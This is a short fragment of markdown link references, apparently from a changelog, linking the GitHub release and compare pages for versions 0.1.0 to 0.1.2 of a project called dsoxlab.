[0.1.2]: https://github.com/stephrobert/dsoxlab/compare/v0.1.1...v0.1.2
[0.1.1]: https://github.com/stephrobert/dsoxlab/compare/v0.1.0...v0.1.1
[0.1.0]: https://github.com/stephrobert/dsoxlab/releases/tag/v0.1.0
